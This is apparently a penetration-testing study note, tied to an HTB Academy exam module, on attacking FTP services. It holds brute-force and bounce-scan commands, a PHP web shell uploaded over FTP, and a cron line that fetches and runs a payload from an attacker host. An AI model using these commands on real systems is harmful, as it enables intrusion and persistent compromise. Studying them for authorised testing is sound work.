```markdown
---
tags:
  - cpts
  - penetration-testing
  - ftp-attacks
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# FTP (File Transfer Protocol) Attacks

> **🎯 Objective:** Understand and apply practical attack methodologies against FTP services to gain unauthorized access, escalate privileges, or exploit misconfigurations.

---

## 📋 Overview

This document covers exploitation techniques against FTP services, focusing on practical attack methodologies from HTB Academy's "Attacking Common Services" module. Unlike enumeration, these techniques aim to gain unauthorized access, escalate privileges, or exploit misconfigurations.

> **"The File Transfer Protocol (FTP) is a standard network protocol used to transfer files between computers. We can abuse misconfigurations or excessive privileges, exploit known vulnerabilities or discover new vulnerabilities."**

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -p21 --script=ftp-anon,ftp-bounce,ftp-libopie,ftp-proftpd-backdoor,ftp-vsftd-backdoor,ftp-vuln-cmd target_ip
```

### Service-Specific Enumeration
```bash
# Test anonymous access
ftp target_ip

# Automated download of accessible files
wget -m --no-passive ftp://anonymous:anonymous@target_ip
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Anonymous access enabled | Unauthorized file access, credential compromise | High |
| Weak credentials | Credential compromise, unauthorized access | Medium |
| FTP bounce attack capability | Internal network reconnaissance, lateral movement | High |
| Write permissions in web directories | Web shell upload, remote code execution | Critical |

### Misconfiguration Checklist
- [ ] Anonymous access enabled
- [ ] Weak or default credentials
- [ ] Write permissions in web directories
- [ ] FTP bounce attack capability

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Anonymous Authentication Abuse
```bash
# Test anonymous access
ftp target_ip
# Username: anonymous
# Password: anonymous (or any email address)

# HTB Academy example session:
$ ftp 192.168.2.142
Connected to 192.168.2.142.
220 (vsFTPd 2.3.4)
Name (192.168.2.142:user): anonymous
331 Please specify the password.
Password: anonymous
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp>
```

### Attack Vector 2: Brute Force with Medusa
```bash
# Single user brute force
medusa -u admin -P /usr/share/wordlists/rockyou.txt -h target_ip -M ftp

# HTB Academy example:
medusa -u fiona -P /usr/share/wordlists/rockyou.txt -h 10.129.203.7 -M ftp
```

### Attack Vector 3: FTP Bounce Attack Exploitation
```bash
# Nmap FTP bounce scan
nmap -Pn -v -n -p80 -b anonymous:password@10.10.110.213 172.17.0.2

# Manual FTP Bounce Attack
ftp vulnerable_ftp_server
ftp> port 192,168,1,100,0,22  # Target 192.168.1.100:22
```

### Attack Vector 4: File System Exploitation
```bash
# Web Shell Upload Attack
echo '<?php system($_GET["cmd"]); ?>' > shell.php
ftp> cd /var/www/html
ftp> put shell.php
ftp> quit

curl "http://target_ip/shell.php?cmd=whoami"
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# SUID binaries, configuration abuse
find / -perm -u=s -type f 2>/dev/null
cat /etc/passwd
```

### Persistence & Lateral Movement
```bash
# SSH keys, cron jobs, web shells
ssh-keygen -t rsa -f ~/.ssh/id_rsa
ssh-copy-id user@target_ip
crontab -e
echo "*/5 * * * * wget http://attacker_ip/payload.sh; bash payload.sh" | crontab -
```

---

## 🗺️ Exam Mental Model

```text
FTP Attacks -> Discovery & Enumeration -> Vulnerability Identification -> Exploitation -> Post-Exploitation
  - Anonymous Access Abuse
  - Brute Force with Medusa
  - FTP Bounce Attack
  - File System Exploitation
```

> [!SUCCESS] FTP Rule of Thumb
> Always test for anonymous access and weak credentials before attempting more complex attacks.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Anonymous Access Abuse | Monitor FTP logs for unauthorized access attempts | Disable anonymous login, restrict write permissions |
| Brute Force with Medusa | Implement account lockout policies, use strong passwords | Use multi-factor authentication (MFA) |
| FTP Bounce Attack | Network monitoring and anomaly detection | Restrict FTP bounce capabilities, monitor network traffic |
| File System Exploitation | Monitor file system changes, log access attempts | Limit permissions on critical directories |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Test for anonymous access and weak credentials.
> 2. Use FTP bounce attacks to scan internal networks.
> 3. Exploit write permissions in web directories for remote code execution.

---

## 🔗 Related Topics

- [[Common Vulnerabilities]]
- [[Service Enumeration Techniques]]
- [[Privilege Escalation]]

---

## 🧪 Practice

- [ ] HTB Room: FTP Attacks
- [ ] CTF Challenge: File Transfer Exploitation
```

This structured format provides a clear and concise guide for understanding and applying FTP attack methodologies in penetration testing scenarios.